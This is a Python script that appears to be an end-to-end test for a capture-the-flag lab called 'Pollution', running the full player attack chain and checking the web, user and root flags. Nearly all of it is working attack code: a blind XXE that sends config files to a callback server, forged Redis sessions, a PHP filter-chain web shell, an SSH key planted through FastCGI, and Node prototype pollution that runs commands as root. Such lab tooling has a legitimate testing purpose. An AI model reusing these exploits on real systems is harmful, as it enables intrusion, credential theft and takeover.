#!/usr/bin/env python3
from __future__ import annotations

import base64
import os
import re
import shlex
import secrets
import socket
import subprocess
import tempfile
import threading
import time
import urllib.parse
import xml.etree.ElementTree as ET
from html.parser import HTMLParser
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

import requests
from php_filter_chain_generator import generate_filter_chain

BASE = "http://collect.htb"
FORUM = "http://forum.collect.htb"
DEVELOPERS = "http://developers.collect.htb"
CALLBACK_HOST = "pollution-attacker"
CALLBACK_PORT = 8001
EXPECTED_WEB = os.environ["EXPECTED_WEB_FLAG"]
EXPECTED_USER = os.environ["EXPECTED_USER_FLAG"]
EXPECTED_ROOT = os.environ["EXPECTED_ROOT_FLAG"]
REDIS_PASSWORD = os.environ.get("REDIS_PASSWORD", "COLLECTR3D1SPASS")


def check(condition: bool, message: str) -> None:
    if not condition:
        raise AssertionError(message)
    print("[PASS] " + message, flush=True)


class Inputs(HTMLParser):
    def __init__(self):
        super().__init__()
        self.values = {}

    def handle_starttag(self, tag, attrs):
        if tag.lower() != "input":
            return
        item = dict(attrs)
        name = item.get("name")
        if name:
            self.values[name] = item.get("value", "")


class CallbackState:
    file_path = "/var/www/collect/public/config.php"
    data = None
    event = threading.Event()


class CallbackHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path == "/xxe.dtd":
            dtd = (
                f'<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource={CallbackState.file_path}">\n'
                f'<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM \'http://{CALLBACK_HOST}:{CALLBACK_PORT}/exfil?%file;\'>">\n'
                '%eval;\n%exfil;\n'
            )
            body = dtd.encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/xml")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
            return
        if self.path.startswith("/exfil?"):
            CallbackState.data = urllib.parse.unquote(self.path.split("?", 1)[1])
            CallbackState.event.set()
            self.send_response(204)
            self.end_headers()
            return
        self.send_response(404)
        self.end_headers()

    def log_message(self, *_):
        pass


def start_callback_server() -> ThreadingHTTPServer:
    server = ThreadingHTTPServer(("0.0.0.0", CALLBACK_PORT), CallbackHandler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    return server


def get_role_token() -> str:
    forum = requests.Session()
    page = forum.get(FORUM + "/member.php?action=register", timeout=15)
    check(page.status_code == 200, "MyBB registration page is available")
    parser = Inputs()
    parser.feed(page.text)
    if "agree" in parser.values:
        agreement_fields = dict(parser.values)
        agreement_fields.update({"action": "register", "step": "agreement"})
        page = forum.post(FORUM + "/member.php", data=agreement_fields, timeout=15, allow_redirects=True)
        check(page.status_code == 200 and "regsubmit" in page.text, "MyBB terms agreement opens the registration form")
        parser = Inputs()
        parser.feed(page.text)
    username = "forum_" + secrets.token_hex(4)
    password = "Forum-CI-" + secrets.token_urlsafe(10)
    email = username + "@example.test"
    fields = dict(parser.values)
    fields.update({
        "action": "do_register",
        "step": "registration",
        "username": username,
        "password": password,
        "password2": password,
        "email": email,
        "email2": email,
        "regsubmit": fields.get("regsubmit", "Submit Registration"),
    })
    registered = forum.post(FORUM + "/member.php", data=fields, timeout=20, allow_redirects=True)
    check(registered.status_code == 200 and bool(forum.cookies.get("mybbuser")), "MyBB registration creates and authenticates a member")
    login_page = forum.get(FORUM + "/member.php?action=login", timeout=15)
    login_parser = Inputs()
    login_parser.feed(login_page.text)
    login_fields = dict(login_parser.values)
    login_fields.update({"action": "do_login", "username": username, "password": password, "remember": "yes"})
    logged_in = forum.post(FORUM + "/member.php", data=login_fields, timeout=15, allow_redirects=True)
    check(logged_in.status_code == 200, "MyBB member login completes")

    direct_upload = forum.get(FORUM + "/uploads/proxy_history.txt", timeout=15)
    check(direct_upload.status_code in (403, 404), "Burp history cannot be fetched directly from the uploads directory")
    board = forum.get(FORUM + "/forumdisplay.php?fid=2", timeout=15)
    check("I had problems with the Pollution API" in board.text, "Employee forum contains the API investigation thread")
    thread_ids = re.findall(r"showthread\.php\?tid=(\d+)", board.text)
    attachment_id = None
    for tid in thread_ids:
        thread = forum.get(FORUM + "/showthread.php?tid=" + tid, timeout=15)
        if "I had problems with the Pollution API" in thread.text:
            match = re.search(r"attachment\.php\?aid=(\d+)", thread.text)
            if match:
                attachment_id = match.group(1)
                break
    check(attachment_id is not None, "API investigation thread exposes its real MyBB attachment")
    attachment = forum.get(FORUM + "/attachment.php?aid=" + attachment_id, timeout=15)
    check(attachment.status_code == 200 and b"<items" in attachment.content, f"Registered employee can download the Burp history (HTTP {attachment.status_code}; body={attachment.text[:240]!r})")
    export = ET.fromstring(attachment.content)
    for request_node in export.findall(".//request"):
        if not request_node.text:
            continue
        raw = base64.b64decode("".join(request_node.text.split())).decode("utf-8", "replace")
        match = re.search(r"token=([a-f0-9]{32})", raw)
        if match:
            return match.group(1)
    raise AssertionError("role-management token not present in the downloaded Burp history")


def register_main_user() -> requests.Session:
    session = requests.Session()
    page = session.get(BASE + "/register", timeout=10)
    check(page.status_code == 200, "Collect registration page renders")
    username = "ci_" + secrets.token_hex(4)
    password = "CI-Pollution-" + secrets.token_urlsafe(10)
    result = session.post(BASE + "/register", data={
        "action": "register",
        "username": username,
        "password": password,
        "display_name": "Pollution CI Tester",
    }, timeout=10, allow_redirects=True)
    check(result.status_code == 200 and "Account created" in result.text, "Collect registration creates an account")
    login = session.post(BASE + "/login", data={
        "action": "login",
        "username": username,
        "password": password,
    }, timeout=10, allow_redirects=True)
    check(login.status_code == 200, "Collect login succeeds")
    check(bool(session.cookies.get("PHPSESSID")), "Collect issues a PHPSESSID")
    return session


def promote_collect_account(session: requests.Session, role_token: str) -> None:
    response = session.post(BASE + "/set/role/admin", data={"token": role_token}, timeout=10, allow_redirects=False)
    check(response.status_code == 302 and response.headers.get("Location") == "/admin",
          "Burp token grants the Collect account administrative access")
    admin = session.get(BASE + "/admin", timeout=10)
    check(admin.status_code == 200 and "Manage API" in admin.text, "Collect admin API console is available")


def register_internal_api_user(session: requests.Session) -> tuple[str, str]:
    username = "api_" + secrets.token_hex(4)
    password = "Api-CI-" + secrets.token_urlsafe(12)
    xml = (
        '<?xml version="1.0" encoding="UTF-8"?>'
        '<root><method>POST</method><uri>/auth/register</uri>'
        f'<user><username>{username}</username><password>{password}</password></user></root>'
    )
    response = session.post(BASE + "/api", data={"manage_api": xml}, timeout=15)
    check(response.status_code == 200 and response.json().get("Status") == "Ok",
          "Collect XML proxy creates a real internal API account")
    return username, password


def trigger_xxe(session: requests.Session, server: ThreadingHTTPServer) -> str:
    CallbackState.file_path = "/var/www/collect/public/config.php"
    CallbackState.data = None
    CallbackState.event.clear()
    xml = (
        '<?xml version="1.0"?>'
        '<!DOCTYPE root [<!ENTITY % remote SYSTEM "http://'
        + CALLBACK_HOST + ':' + str(CALLBACK_PORT)
        + '/xxe.dtd">%remote;]>'
        '<root><method>GET</method><uri>/documentation</uri></root>'
    )
    response = session.post(BASE + "/api", data={"manage_api": xml}, timeout=20)
    check(response.status_code == 200, "XML API accepts the request containing the external DTD")
    check(CallbackState.event.wait(10), "PHP XML parser performs the out-of-band entity request")
    decoded = base64.b64decode(CallbackState.data).decode("utf-8", "replace")
    check("COLLECT_DB_PASS" in decoded and "COLLECT_ADMIN_TOKEN" in decoded,
          "XXE discloses the real Collect configuration file")
    return decoded


def reuse_redis_session(session: requests.Session) -> str:
    session_id = session.cookies.get("PHPSESSID")
    key = "PHPREDIS_SESSION:" + session_id
    result = subprocess.run([
        "redis-cli", "-h", "pollution-target", "-p", "6379", "-a", REDIS_PASSWORD,
        "SET", key, "auth|b:1;"
    ], text=True, capture_output=True, timeout=10)
    check(result.returncode == 0 and "OK" in result.stdout, "Redis session record is modified")
    response = requests.get(
        DEVELOPERS + "/index.php?page=home",
        auth=("developers_group", "r0cket"),
        cookies={"PHPSESSID": session_id},
        timeout=15
    )
    check(response.status_code == 200 and "Integration overview" in response.text,
          "The reused PHPSESSID opens the developers portal")
    check(EXPECTED_WEB in response.text, "Developer integration record reveals the Web Flag")
    return session_id


FILTER_CHAIN = None

def run_www_command(session_id: str, command: str) -> str:
    global FILTER_CHAIN
    if FILTER_CHAIN is None:
        code = "<?=shell_exec($_GET[0])?>"
        encoded = base64.b64encode(code.encode()).decode().replace("=", "")
        FILTER_CHAIN = generate_filter_chain(encoded)
    response = requests.get(
        DEVELOPERS + "/index.php",
        params={"page": FILTER_CHAIN, "0": command},
        auth=("developers_group", "r0cket"),
        cookies={"PHPSESSID": session_id},
        timeout=40
    )
    check(response.status_code == 200, f"PHP filter-chain include request returns HTTP {response.status_code}: {response.text[:500]!r}")
    return response.text


def get_www_data_shell(session_id: str) -> None:
    output = run_www_command(session_id, "id")
    check("uid=33(www-data)" in output, "PHP filter-chain inclusion executes as www-data")


def ssh_args(key_path: str) -> list[str]:
    return [
        "ssh", "-i", key_path,
        "-o", "IdentitiesOnly=yes",
        "-o", "StrictHostKeyChecking=no",
        "-o", "UserKnownHostsFile=/dev/null",
        "-o", "LogLevel=ERROR",
        "-o", "ConnectTimeout=5",
    ]


def get_victor_ssh(key_path: str, session_id: str) -> None:
    subprocess.run(
        ["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", key_path],
        check=True, timeout=15
    )
    public_key = open(key_path + ".pub", encoding="utf-8").read().strip()
    php_code = (
        "<?php file_put_contents('/home/victor/.ssh/authorized_keys', '"
        + public_key
        + "' . chr(10)); chmod('/home/victor/.ssh/authorized_keys', 0600); echo 'FCGI-EXECUTED-UID:' . posix_geteuid(); ?>"
    )
    encoded_php = base64.b64encode(php_code.encode()).decode()
    remote_command = (
        "printf '%s' " + shlex.quote(encoded_php)
        + " | base64 -d > /tmp/pollution-fcgi.php; "
        + "CONTENT_LENGTH=$(wc -c < /tmp/pollution-fcgi.php); "
        + "env -i "
        + "SCRIPT_FILENAME=/var/www/developers/public/index.php "
        + "REQUEST_METHOD=POST "
        + "REQUEST_URI=/index.php?page=home "
        + "QUERY_STRING=page=home "
        + "DOCUMENT_ROOT=/var/www/developers/public "
        + "SERVER_PROTOCOL=HTTP/1.1 "
        + "GATEWAY_INTERFACE=CGI/1.1 "
        + "SERVER_SOFTWARE=Apache "
        + "REMOTE_ADDR=127.0.0.1 "
        + "REMOTE_PORT=12345 "
        + "SERVER_ADDR=127.0.0.1 "
        + "SERVER_PORT=80 "
        + "SERVER_NAME=developers.collect.htb "
        + "CONTENT_TYPE=application/x-www-form-urlencoded "
        + "CONTENT_LENGTH=$CONTENT_LENGTH "
        + "PHP_VALUE=" + shlex.quote("allow_url_include=1\nallow_url_fopen=1\nauto_prepend_file=data://text/plain;base64," + encoded_php) + " "
        + "/usr/bin/cgi-fcgi -bind -connect 127.0.0.1:9000 "
        + "< /tmp/pollution-fcgi.php"
    )
    output = run_www_command(session_id, remote_command)
    check("Content-type:" in output or "Status:" in output,
          f"FastCGI request returned an HTTP response: {output[:1200]!r}")

    result = subprocess.run(
        ssh_args(key_path) + ["victor@pollution-target", "id"],
        text=True, capture_output=True, timeout=15
    )
    check(result.returncode == 0 and "uid=1002(victor)" in result.stdout,
          "FastCGI pivot provides a real victor SSH session")
    user_flag = subprocess.run(
        ssh_args(key_path) + ["victor@pollution-target", "cat /home/victor/user.txt"],
        text=True, capture_output=True, timeout=15, check=True
    ).stdout.strip()
    check(user_flag == EXPECTED_USER, "Victor reads the fixed User Flag")


def exploit_node_prototype_pollution(key_path: str, api_user: str, api_password: str, db_password: str) -> None:
    sql = "UPDATE users SET role='admin' WHERE username='" + api_user + "'"
    remote = (
        "MYSQL_PWD=" + shlex.quote(db_password)
        + " mariadb --protocol=tcp -h127.0.0.1 -uwebapp_user pollution_api -e "
        + shlex.quote(sql)
    )
    update = subprocess.run(
        ssh_args(key_path) + ["victor@pollution-target", remote],
        text=True, capture_output=True, timeout=20
    )
    check(update.returncode == 0, "Victor can update the internal API role in MariaDB")

    tunnel = subprocess.Popen(
        ssh_args(key_path) + [
            "-N", "-L", "127.0.0.1:13000:127.0.0.1:3000", "victor@pollution-target"
        ],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
    )
    try:
        api = "http://127.0.0.1:13000"
        for _ in range(30):
            try:
                health = requests.get(api + "/health", timeout=2)
                if health.status_code == 200:
                    break
            except requests.RequestException:
                time.sleep(0.5)
        else:
            raise AssertionError("SSH tunnel did not reach the loopback-only Node API")

        login = requests.post(api + "/auth/login", json={
            "username": api_user,
            "password": api_password
        }, timeout=10)
        jwt_token = login.json().get("Header", {}).get("x-access-token", "")
        check(login.status_code == 200 and jwt_token.count(".") == 2,
              "Promoted API account receives an administrator JWT")

        js = (
            "console.log(require('child_process').execSync("
            "'id > /tmp/pollution-root-proof; "
            "cat /root/root.txt >> /tmp/pollution-root-proof'"
            ").toString())//"
        )
        payload = {
            "text": "CI verification message",
            "__proto__": {
                "shell": "/proc/self/exe",
                "argv0": js,
                "NODE_OPTIONS": "--require /proc/self/cmdline"
            }
        }
        response = requests.post(
            api + "/admin/messages/send",
            headers={"x-access-token": jwt_token},
            json=payload,
            timeout=15
        )
        check(response.status_code == 200 and response.json().get("Status") == "Ok",
              "Real admin message route processes the merged JSON object")

        proof = ""
        for _ in range(30):
            result = subprocess.run(
                ssh_args(key_path) + [
                    "victor@pollution-target",
                    "cat /tmp/pollution-root-proof 2>/dev/null || true"
                ],
                text=True, capture_output=True, timeout=10
            )
            proof = result.stdout.strip()
            if EXPECTED_ROOT in proof:
                break
            time.sleep(1)
        check("uid=0(root)" in proof and EXPECTED_ROOT in proof,
              "Node child-process prototype pollution executes as container root and reads the Root Flag")
    finally:
        tunnel.terminate()
        try:
            tunnel.wait(timeout=5)
        except subprocess.TimeoutExpired:
            tunnel.kill()


def main() -> None:
    server = start_callback_server()
    key_path = os.path.join(tempfile.mkdtemp(prefix="pollution-ci-"), "victor_ed25519")
    try:
        print("[1/6] Collect and employee forum", flush=True)
        account = register_main_user()
        role_token = get_role_token()
        promote_collect_account(account, role_token)
        api_user, api_password = register_internal_api_user(account)

        print("[2/6] Blind XXE and source disclosure", flush=True)
        disclosed_config = trigger_xxe(account, server)
        db_match = re.search(r"COLLECT_DB_PASS\s*=\s*['\"]([^'\"]+)['\"]", disclosed_config)
        check(db_match is not None, "XXE-disclosed configuration contains the database credential")
        db_password = db_match.group(1)

        print("[3/6] Redis-backed session manipulation", flush=True)
        session_id = reuse_redis_session(account)

        print("[4/6] PHP filter chain and FastCGI pivot", flush=True)
        get_www_data_shell(session_id)
        get_victor_ssh(key_path, session_id)

        print("[5/6] Node.js prototype pollution", flush=True)
        exploit_node_prototype_pollution(key_path, api_user, api_password, db_password)

        print("[6/6] Full-chain acceptance", flush=True)
        print("Pollution complete player-path E2E: PASS", flush=True)
    finally:
        server.shutdown()


if __name__ == "__main__":
    main()
